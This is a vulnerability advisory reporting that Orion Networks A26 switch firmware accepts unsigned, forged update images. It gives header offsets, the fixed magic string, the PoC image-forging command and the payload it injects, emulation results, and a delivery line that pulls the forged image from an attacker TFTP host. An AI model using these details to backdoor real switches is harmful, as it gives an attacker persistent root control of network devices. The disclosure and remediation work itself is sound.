# Orion Networks A26 — Firmware update accepts unsigned images (CWE-347)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` (on-path/rogue server during administrator-initiated TFTP/FTP upgrade; direct upload with administrator credentials scores 7.2 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`) |
| Affected firmware | `Orion_A26_7.0.3.5(R0203.0032).zip` — NOS image `Orion_A26_7.0.3.5(R0203.0032)_nos.img` (6,713,118 B) + boot ROM `Orion_Alpha_A26_7.1.11_boot.rom` |
| SHA-256 | zip `36e423bfa93f890e8d0eecb76a5870f024d48677c471b609176f2eaa37b8084d`; `nos.img` `765296d5538d720a53f8f0761e77cd950a1e185e2f70daa35bda27e6b132624e` |
| Vendor | Orion Networks (Broadcom BCM5836 reference NOS, "Linux-2.6.21" image) |
| Firmware ID | B09-24 |
| Report date | 2026-12-29 |

## CVE Submission Summary
Orion Networks A26 firmware 7.0.3.5(R0203.0032) accepts unsigned and attacker-forged firmware images without verifying any cryptographic signature, MAC, or trusted key. The single-image write gate checks only attacker-controlled header strings and a length field, allowing an attacker-supplied image with a root payload to be written as genuine firmware.
- **Affected Product & Firmware:** Orion Networks A26, `Orion_A26_7.0.3.5(R0203.0032)` (`nos.img` and `boot.rom` update paths).
- **Vulnerability Type & CWE:** CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-345 (Insufficient Verification of Data Authenticity).
- **Vulnerable Component / Function:** `fsImplWrite` (0xF88EE0) → `fsFileValidCheck` (0xF88470) in the `nos` daemon.
- **Attack Vector & Preconditions:** Network on-path/rogue TFTP or FTP server during an administrator-initiated upgrade (CVSS 7.5, AV:N/AC:H/PR:N/UI:R), or direct image upload via management access / device-side TFTP server.
- **Confirmed Impact:** Persistent arbitrary code execution as root at boot; dynamic execution of the vendor verifier and initramfs confirmed acceptance of a forged image and root payload execution.

## Summary
The NOS image of the Orion Networks A26 switch is not signed and the switch never verifies any
signature, MAC or key before it stores a new `nos.img` / `boot.rom` on flash. Every update path
(CLI `copy tftp://… flash:/nos.img`, the Web TFTP/FTP client forms, the optional device-side
TFTP/FTP server, SNMP) ends in `fsImplWrite()`, whose gate `fsFileValidCheck()` only compares
two fixed strings and one length field that are all part of the attacker-supplied file.
A forged image with an arbitrary root payload is therefore accepted as a genuine firmware
update. Dynamic verification confirmed that the vendor's unmodified gate code accepts the forged
image and hands it to the flash write path, and that its injected payload executes as root at boot.

## Vulnerability Details

**Image format** (`*_nos.img`, verified by re-parsing the file): a 0x100-byte vendor header —
`"nos.img"` at +0x00, big-endian length at +0x0C (= file size − 0x10), big-endian **CRC32** at
+0x10 (zlib CRC32 over bytes 0x100..EOF), fixed magic `"TSc=CFE@=H=UofB"` at +0x60 — followed by
a uImage header (LZMA-compressed Linux 2.6.21.1 kernel, 0x140..), whose gzip'ed newc initramfs
holds `/nos.lzma` (the 22.9 MB `nos` daemon, unstripped), `/bin/busybox`, `/etc/init.sh`.

**Write path** (symbols from the unstripped `nos`): `writeLocalFile` (0xEF3FEC) →
`fs_write_file` (0xF5B7AC, `opt = -1`) → `fsFuncWrite` (0xF84818) → `fsImplWrite` (0xF88EE0) →
`fsFileValidCheck` (0xF88470) → `fsWrite` (0xF8D684, open/write/close on the flash FAT).
The gate is real, but everything it compares comes from the file itself:

![image](image/1.png)

`fsImplWrite` picks the rule for the destination name with `fsFileOptGet` (`optRuleTbl` @
0x162DA54; entry 3 = suffix `img`, file options @0x162E0C8: type 0, flags 0x13, header size 0)
and passes `checkOpt = fileOpt->flags[8]` (0x13) to `fsFileValidCheck`. With 0x13 exactly
three tests run for a `nos.img`:

| bit | code | test | error |
|---|---|---|---|
| 0x10 | `fsSinglePkgCheck` 0xF8CDCC | `len >= be32(buf+0x0C) + 0x10` — a **length field only** | −42 |
| 0x01 | `strncmp` @0xF887FC | file starts with `"nos.img"` | −33 |
| 0x02 | `strncmp` @0xF88B94 | `buf+0x60` equals the constant `"TSc=CFE@=H=UofB"` (.rodata 0x13BB10C) | −31 |

Bits 0x04 (version) and 0x08 (type) are clear for this rule, and the CRC32 field at +0x10 is
**not read at all** on this path: the CRC helper `sysCrc32Get` (0xF919C0) is called only from
`fsImgPkgCheck`, `fsRomPkgCheck`, `fsPkgSingleImgGet` (multi-image `pkg`/`rom` containers),
`sysSetBootImgFilename`, `sysSetWarmOrColdResetMagic` and two log functions — `fsSinglePkgCheck`
contains no call at all.

![image](image/2.png)

**No cryptographic verification exists anywhere in the update chain.** `nos` links OpenSSL
statically, but a full xref of the GOT/direct calls shows `RSA_verify` (0x7CC920),
`EVP_VerifyFinal` (0x81DF10), `X509_verify_cert` (0x820DC), `DSA_verify`, `ECDSA_verify` are
only called from TLS (`ssl3_*`), PKCS#7/ASN.1 and OCSP code; none of the `fs*`, `tftp*`,
`ftp*`, `snmpSetBootImg`, `sysWriteBootrom` functions references them. The boot ROM
(U-Boot derived) contains no RSA/SHA/sign/cert material either, only the same error table
("Pkg CRC error", "Magic string mismatching.", "New version exist.").

Additional static observations: when the global `isForceUpdate`
is set, `writeLocalFile` calls `fs_write_file` with `opt = -5` (0xEF41BC); bit 2 of `opt` is
then clear and `fsImplWrite` passes `checkOpt = 0`, i.e. even the three tests above are skipped.
The anti-downgrade check `fsFileVerCheck` (−34) is not applied to NOS images: for rule type 0
`fsFileValidCheck` skips it (`vlen == len`), it only runs for boot-ROM types 1, 2 and 8. The
version-existence message `"\r\nThe newer version exists!\r\n"` is referenced at 0xF88CCC
(string address 0x13BB144).

## Proof of Concept
`poc/forge_nos_img.py` rebuilds a valid-looking image from the vendor file in a few seconds,
using no secret:

```sh
python3 poc/forge_nos_img.py Orion_A26_7.0.3.5\(R0203.0032\)_nos.img nos_forged.img
#  payload : etc/init.sh + 150-byte command; etc/profile: "./nos_console" -> "/bin/sh"
#  uImage : size=6697250 dcrc=b3283063 hcrc=853dec68          (both CRCs valid)
#  vendor : [0x0c]=6697330 (file-16)  [0x10]=b70df339 = crc32(uImage)   magic@0x60 intact
#  nos_forged.img  6697570 bytes  sha256=fcc9a8ea4c2d4c287d4c3da6ffd437af13241682d86cbe6e04eb8e52d2dd966f
```

It unpacks LZMA → gzip → cpio, appends to `/etc/init.sh` (run by `/etc/inittab` `::sysinit`
as root) `echo "B09-24 PoC: attacker code ran as root at sysinit" > /tmp/b09-24-poc`, replaces
`./nos_console` (the authenticated vendor CLI) with `/bin/sh` in `/etc/profile`, then
re-compresses the three containers and recomputes the plain CRC32 values.
Delivery on a real switch: `copy tftp://<attacker>/nos_forged.img flash:/nos.img` (CLI, Web
`/goform/tftpClientService` or `/goform/ftpClientServer`), then reload.

## Impact
An attacker who can supply the image — an on-path attacker between the switch and the TFTP/FTP
server during a routine update, a rogue update server, anyone with management access, or an
unauthenticated client when the optional device-side TFTP server (`tftp server enable`) is on —
installs arbitrary code that runs as root at every boot: persistent backdoor, trivial
replacement of the management daemon (`nos`) or the boot ROM, loss of integrity of the device
and of the network it controls. CRC32 and two fixed strings give no protection.

## Suggested Remediation
1. Sign `nos.img` and `boot.rom` (e.g. RSA-3072/ECDSA P-256 over a SHA-256 digest of the
   image) and verify the signature against a public key stored in the boot ROM **before**
   anything is written to flash and again in the boot ROM before booting.
2. Fail closed: reject images without a valid signature, remove the `checkOpt = 0`
   ("force update") path, and fetch updates only over an authenticated channel (HTTPS/SSH).
3. Add an anti-rollback counter that is not part of the unsigned image.

## Emulation Verification

**User-mode execution of unmodified vendor gate code.** `poc/emu/run_l2.sh` links a small
driver (`poc/emu/drv.c`, compiled with clang for MIPS32 BE) into a scratch copy of `nos` and
runs it under `qemu-mips` with the firmware's own glibc inside a `bwrap` jail. The driver calls
the vendor's unmodified `fsFileValidCheck` and `fsImplWrite` functions with exactly the
arguments used during a real `nos.img` update.

```sh
PYTHON=~/.conda/envs/iotverify/bin/python poc/emu/run_l2.sh <report_dir> <unpacked_dir> <img_dir> <out_dir>
#   -> qemu-mips -L rootfs nos_drv img/nos.img img/nos_forged.img img/nos_forged_stalecrc.img img/nos_forged_badmagic.img
#   -> qemu-mips -L rootfs nos_drv --impl img/<image>          (fsImplWrite end to end)
```

| image | vendor `fsFileValidCheck(0x13, …)` | vendor `fsImplWrite("flash:/nos.img", …, opt=-1)` |
|---|---|---|
| original `nos.img` | 0 — accepted | passes the gate, `fsWrite` called (6,713,118 B) |
| **forged `nos_forged.img`** | **0 — accepted** | **passes the gate, `fsWrite` called (6,697,570 B)** |
| forged, CRC32 field left stale | 0 — accepted (CRC is never compared) | — |
| forged, magic at +0x60 changed to `XSc=…` | −31 — rejected ("Invalid File: typeoffset:96, …") | rejected, `fsWrite` never called |

![image](image/3.png)

The `--impl` mode replaces the GOT slot of `fsWrite()` (the open/write/close helper that
`fsImplWrite` calls after the gate) with a hook that reports the call instead of writing to
flash. In the accepted cases, `fsImplWrite` passes the gate and invokes the hooked `fsWrite`
with the forged buffer (6,697,570 bytes, starting with `nos.img`); the subsequent rename step
returns −1 after the write call has already been dispatched.

![image](image/4.png)

**Full-system boot of the image initramfs.** `poc/emu/fs_boot.py <nos.img> <label> <outdir>`
boots the image's own initramfs in `qemu-system-mips -M malta` with
`vmlinux-4.19.0-21-4kc-malta` plus an observer script. With the original image (control), no
marker file is created and `/etc/profile` hands the console to `./nos_console`. With the forged
image, the injected command runs as **root** at sysinit (creating `/tmp/b09-24-poc` owned by
uid 0 with `B09-24 PoC: attacker code ran as root at sysinit`) and the console is `/bin/sh`.

![image](image/5.png)

Raw logs: `poc/emu/logs/` (`l2_gate.txt`, `l2_impl.txt`, `console-original.log`,
`console-forged.log`, `vm-*.log`). Screenshots 3–5 show these logs with blank lines and the
repeated rule-lookup debug lines removed.

## References
- Firmware URL: https://data.nag.wiki/Orion%20Networks/Firmwares/A26/Orion_A26_7.0.3.5%28R0203.0032%29.zip
- Firmware ID: B09-24
- PoC and emulation sources: `poc/forge_nos_img.py`, `poc/emu/` (see `poc/README.md`)
